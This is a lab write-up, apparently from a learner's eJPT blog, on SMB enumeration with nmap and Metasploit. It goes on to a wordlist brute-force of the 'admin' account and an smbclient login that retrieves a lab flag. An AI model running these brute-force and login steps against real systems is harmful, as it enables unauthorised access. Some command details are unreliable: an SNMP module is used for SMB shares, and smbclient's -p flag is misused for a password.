---
title: "SMB Enumeration - eJPT Lab"
date: 2026-12-22 10:00:00 +0700
categories: [eJPT, Enumeration]
tags: [auxiliary, enumeration, SMB]
# image: /assets/img/posts/box-name/cover.png   # optional cover image
---

> Perform enumeration on SMB server with Metasploit
{: .prompt-info }

## Overview

The target is told to be running an SMB server, let's run an nmap scan to confirm it

- **Target:** `192.168.97.3`
- **Attacker:** `192.168.97.2`
- **OS:** Linux

## Recon

```bash
sudo nmap -Pn -sV -F 192.168.97.3
```

![Nmap scan](/assets/posts/SMB_enum/nmap.png)
_Nmap results_

## Enumeration

Open MSF and use the auxiliary/scanner/smb/smb_version module to identify what version is currently running 

```bash
use auxiliary/scanner/smb/smb_version
set RHOSTS 192.168.97.3
run
```


![version](/assets/posts/SMB_enum/version.png)
_Version identified_

Now I will use a module called auxiliary/scanner/smb/smb_enumusers to identify the current user available on the server

```bash
use auxiliary/scanner/smb/smb_enumusers 
set RHOSTS 192.168.97.3
run
```

![Users](/assets/posts/SMB_enum/users.png)
_Available user_

Let's run a share file enum module to see the public files too 

```bash
use auxiliary/scanner/snmp/snmp_enumshares
set RHOSTS 192.168.97.3 
set ShowFiles true
run
```

![files](/assets/posts/SMB_enum/share.png)

I can confirm that there is a user name admin, let's perform a brute-force attack to the smb server so that we could read the public file :D

```bash
use auxiliary/scanner/smb/smb_login 
set SMBUser admin
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
set STOP_ON_SUCCESS true
run
```

![brute](/assets/posts/SMB_enum/brute.png)


## Exploitation

Now let's log in with the credentials found and read the file

```bash
smbclient //192.168.97.3/public -U admin -p 'password' 
ls
cd secret
get flag
```

![Shell](/assets/posts/SMB_enum/flag.png)
_Got the flag_

## Proof / Loot

- Flag: 03ddb97933e716f5057a18632badb3b4
- Credentials found: admin:password

## Lessons Learned

- enumshares can be used to identify what file is being shared on the SMB server
- users found -> brute force

